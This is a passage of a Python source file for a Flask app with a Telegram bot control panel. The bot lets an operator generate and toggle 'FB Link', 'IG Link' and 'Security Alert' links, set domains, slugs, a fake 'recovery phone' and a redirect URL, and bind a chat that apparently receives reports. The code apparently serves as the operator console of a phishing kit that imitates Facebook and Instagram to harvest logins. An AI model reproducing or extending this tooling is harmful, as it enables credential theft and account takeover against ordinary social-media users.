            msg = format_single_fb_link()

    send_tg_message(token, chat_id, msg, reply_markup=build_control_keyboard())


def bot_polling_loop() -> None:
    global LAST_PROCESSED_UPDATE_ID
    offset = LAST_PROCESSED_UPDATE_ID + 1 if LAST_PROCESSED_UPDATE_ID > 0 else 0

    while True:
        with STATE_LOCK:
            token = CONFIG.get("bot_token", "").strip()

        if not token:
            threading.Event().wait(5)
            continue

        try:
            resp = requests.get(
                tg_api_url(token, "getUpdates"),
                params={"offset": offset, "timeout": 20},
                timeout=28,
            )
            if resp.status_code != 200:
                print(f"[TG POLL HTTP {resp.status_code}] {resp.text}", flush=True)
                threading.Event().wait(3)
                continue

            payload = resp.json()
            if not payload.get("ok"):
                print(f"[TG POLL NOT OK] {payload}", flush=True)
                threading.Event().wait(3)
                continue

            updates = payload.get("result") or []
            for upd in updates:
                update_id = upd.get("update_id")
                if not isinstance(update_id, int):
                    continue

                with STATE_LOCK:
                    if update_id <= LAST_PROCESSED_UPDATE_ID:
                        continue
                    LAST_PROCESSED_UPDATE_ID = update_id
                    offset = update_id + 1
                    current_admin = CONFIG.get("admin_chat_id", "").strip()

                msg = upd.get("message") or {}
                chat = msg.get("chat") or {}
                chat_id = str(chat.get("id") or "")
                text = (msg.get("text") or "").strip()

                if not chat_id or not text:
                    continue

                if current_admin and chat_id != current_admin:
                    continue

                lower_cmd = text.lower()

                if lower_cmd.startswith("/start") or lower_cmd.startswith("/help") or lower_cmd in ("menu", "/menu"):
                    set_pending_action(chat_id, None)
                    info = get_service_links()
                    help_msg = (
                        "🤖 <b>SERVICE CONTROL PANEL</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━\n\n"
                        "🌐 <b>Single Base Domain</b>\n"
                        f"  • <b>Domain:</b> <code>{html.escape(info['base_url'])}</code>\n\n"
                        "🔗 <b>Single-Link Commands</b>\n"
                        "  • <code>/fblink</code> or <b>📘 FB Link</b>\n"
                        "  • <code>/iglink</code> or <b>📸 IG Link</b>\n"
                        "  • <code>/alertlink</code> or <b>🛡️ Alert Link</b>\n\n"
                        "⚡ <b>Service ON/OFF Toggles</b>\n"
                        "  • <code>/fbtoggle</code> or <b>📘 FB OFF/ON</b>\n"
                        "  • <code>/igtoggle</code> or <b>📸 IG OFF/ON</b>\n"
                        "  • <code>/alerttoggle</code> or <b>🛡️ Alert OFF/ON</b>\n\n"
                        "⚙️ <b>Domain &amp; Slug Setup</b>\n"
                        "  • <code>/setdomain &lt;domain&gt;</code>\n"
                        "  • <code>/fbslug &lt;slug&gt;</code> | <code>/igslug &lt;slug&gt;</code> | <code>/secslug &lt;slug&gt;</code>\n"
                        "  • <code>/setphone</code> | <code>/setredirect</code> | <code>/setchat</code> | <code>/status</code>"
                    )
                    send_tg_message(token, chat_id, help_msg, reply_markup=build_control_keyboard())

                elif lower_cmd.startswith("/fblink") or lower_cmd in ("fb link", "📘 fb link"):
                    set_pending_action(chat_id, None)
                    send_tg_message(token, chat_id, format_single_fb_link(), reply_markup=build_control_keyboard())

                elif lower_cmd.startswith("/iglink") or lower_cmd in ("ig link", "📸 ig link"):
                    set_pending_action(chat_id, None)
                    send_tg_message(token, chat_id, format_single_ig_link(), reply_markup=build_control_keyboard())

                elif lower_cmd.startswith("/alertlink") or lower_cmd in ("alert link", "🛡️ alert link", "/seclink"):
                    set_pending_action(chat_id, None)
                    send_tg_message(token, chat_id, format_single_alert_link(), reply_markup=build_control_keyboard())

                elif lower_cmd.startswith("/setdomain") or lower_cmd in ("set domain", "🌐 set domain"):
                    parts = text.split(maxsplit=1)
                    if lower_cmd.startswith("/setdomain") and len(parts) > 1 and parts[1].strip():
                        _apply_domain_update(token, chat_id, parts[1].strip())
                    else:
                        set_pending_action(chat_id, "awaiting_domain")
                        send_tg_message(
                            token,
                            chat_id,
                            "🌐 <b>Enter Base Domain</b>\n"
                            "━━━━━━━━━━━━━━━━━━━━\n\n"
                            "Send your single domain name\n"
                            "(example: <code>example.up.railway.app</code>).",
                            reply_markup=build_control_keyboard(),
                        )

                elif lower_cmd.startswith("/igslug"):
                    parts = text.split(maxsplit=1)
                    raw_slug = parts[1].strip() if len(parts) > 1 else ""
                    _apply_slug_update(token, chat_id, "ig", raw_slug)

                elif lower_cmd.startswith("/secslug") or lower_cmd.startswith("/alertslug"):
                    parts = text.split(maxsplit=1)
                    raw_slug = parts[1].strip() if len(parts) > 1 else ""
                    _apply_slug_update(token, chat_id, "sec", raw_slug)

                elif lower_cmd.startswith("/fbslug") or lower_cmd.startswith("/slug"):
                    parts = text.split(maxsplit=1)
                    raw_slug = parts[1].strip() if len(parts) > 1 else ""
                    _apply_slug_update(token, chat_id, "fb", raw_slug)

                elif lower_cmd.startswith("/fbtoggle") or lower_cmd in ("fb toggle", "fb off/on", "📘 fb toggle", "📘 fb off/on"):
                    with STATE_LOCK:
                        CONFIG["fb_enabled"] = not bool(CONFIG.get("fb_enabled", True))
                        save_config(CONFIG)
                    send_tg_message(token, chat_id, format_single_fb_link(), reply_markup=build_control_keyboard())

                elif lower_cmd.startswith("/igtoggle") or lower_cmd in ("ig toggle", "ig off/on", "📸 ig toggle", "📸 ig off/on"):
                    with STATE_LOCK:
                        CONFIG["ig_enabled"] = not bool(CONFIG.get("ig_enabled", True))
                        save_config(CONFIG)
                    send_tg_message(token, chat_id, format_single_ig_link(), reply_markup=build_control_keyboard())

                elif lower_cmd.startswith("/alerttoggle") or lower_cmd.startswith("/sectoggle") or lower_cmd in ("alert toggle", "alert off/on", "🛡️ alert toggle", "🛡️ alert off/on"):
                    with STATE_LOCK:
                        CONFIG["sec_enabled"] = not bool(CONFIG.get("sec_enabled", True))
                        save_config(CONFIG)
                    send_tg_message(token, chat_id, format_single_alert_link(), reply_markup=build_control_keyboard())

                elif lower_cmd.startswith("/status") or lower_cmd in ("status", "📊 status"):
                    set_pending_action(chat_id, None)
                    info = get_service_links()
                    with STATE_LOCK:
                        cur_admin = CONFIG.get("admin_chat_id", "") or "Not configured"
                        cur_phone = CONFIG.get("recovery_phone") or DEFAULT_PHONE
                        cur_redir = CONFIG.get("redirect_url") or DEFAULT_REDIRECT_URL

                    status_msg = (
                        "📊 <b>SYSTEM STATUS</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━\n\n"
                        "🌐 <b>Domain &amp; Access</b>\n"
                        f"  • <b>Base URL:</b> <code>{html.escape(info['base_url'])}</code>\n"
                        f"  • <b>Admin Chat ID:</b> <code>{html.escape(cur_admin)}</code>\n"
                        f"  • <b>Redirect URL:</b> <code>{html.escape(cur_redir)}</code>\n"
                        f"  • <b>Recovery Phone:</b> <code>{html.escape(mask_phone_number(cur_phone))}</code>\n\n"
                        "⚡ <b>Service States</b>\n"
                        f"  • <b>Facebook:</b> <code>{'ON' if info['fb_enabled'] else 'OFF'}</code> (<code>{html.escape(info['fb_slug'])}</code>)\n"
                        f"  • <b>Instagram:</b> <code>{'ON' if info['ig_enabled'] else 'OFF'}</code> (<code>{html.escape(info['ig_slug'])}</code>)\n"
                        f"  • <b>Security Alert:</b> <code>{'ON' if info['sec_enabled'] else 'OFF'}</code> (<code>{html.escape(info['sec_slug'])}</code>)"
                    )
                    send_tg_message(token, chat_id, status_msg, reply_markup=build_control_keyboard())

                elif lower_cmd.startswith("/setphone") or lower_cmd in ("set number", "📱 set number"):
                    parts = text.split(maxsplit=1)
                    if lower_cmd.startswith("/setphone") and len(parts) > 1 and parts[1].strip():
                        _apply_phone_update(token, chat_id, parts[1].strip())
                    else:
                        set_pending_action(chat_id, "awaiting_phone")
                        send_tg_message(
                            token,
                            chat_id,
                            "📱 <b>Enter Recovery Phone Number</b>\n"
                            "━━━━━━━━━━━━━━━━━━━━\n\n"
                            "Send the phone number only\n"
                            "(example: <code>01712345678</code>).",
                            reply_markup=build_control_keyboard(),
                        )

                elif lower_cmd.startswith("/setredirect") or lower_cmd in ("set redirect", "🔗 set redirect"):
                    parts = text.split(maxsplit=1)
                    if lower_cmd.startswith("/setredirect") and len(parts) > 1 and parts[1].strip():
                        _apply_redirect_update(token, chat_id, parts[1].strip())
                    else:
                        set_pending_action(chat_id, "awaiting_redirect")
                        send_tg_message(
                            token,
                            chat_id,
                            "🔗 <b>Enter Redirect URL</b>\n"
                            "━━━━━━━━━━━━━━━━━━━━\n\n"
                            "Send the destination URL only.",
                            reply_markup=build_control_keyboard(),
                        )

                elif lower_cmd.startswith("/setchat") or lower_cmd in ("bind chat", "📌 bind chat"):
                    with STATE_LOCK:
                        CONFIG["admin_chat_id"] = chat_id
                        CONFIG.setdefault("pending_actions", {}).pop(str(chat_id), None)
                        save_config(CONFIG)
                    send_tg_message(
                        token,
                        chat_id,
                        "📌 <b>Report Chat Bound</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━\n\n"
                        f"  • <b>Chat ID:</b> <code>{html.escape(chat_id)}</code>",
                        reply_markup=build_control_keyboard(),
                    )

                else:
                    pending = get_pending_action(chat_id)
                    if pending == "awaiting_domain":
                        _apply_domain_update(token, chat_id, text)
                    elif pending == "awaiting_phone":
                        _apply_phone_update(token, chat_id, text)
                    elif pending == "awaiting_redirect":
                        _apply_redirect_update(token, chat_id, text)

        except Exception as err:
            print(f"[TG POLL EXC] {err}", flush=True)
            threading.Event().wait(4)


_BOT_THREAD_STARTED = False
_BOT_LOCK = threading.Lock()


def ensure_bot_started() -> None:
    global _BOT_THREAD_STARTED
    with _BOT_LOCK:
        if not _BOT_THREAD_STARTED:
            t = threading.Thread(target=bot_polling_loop, daemon=True)
            t.start()
            _BOT_THREAD_STARTED = True


ensure_bot_started()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False, use_reloader=False)
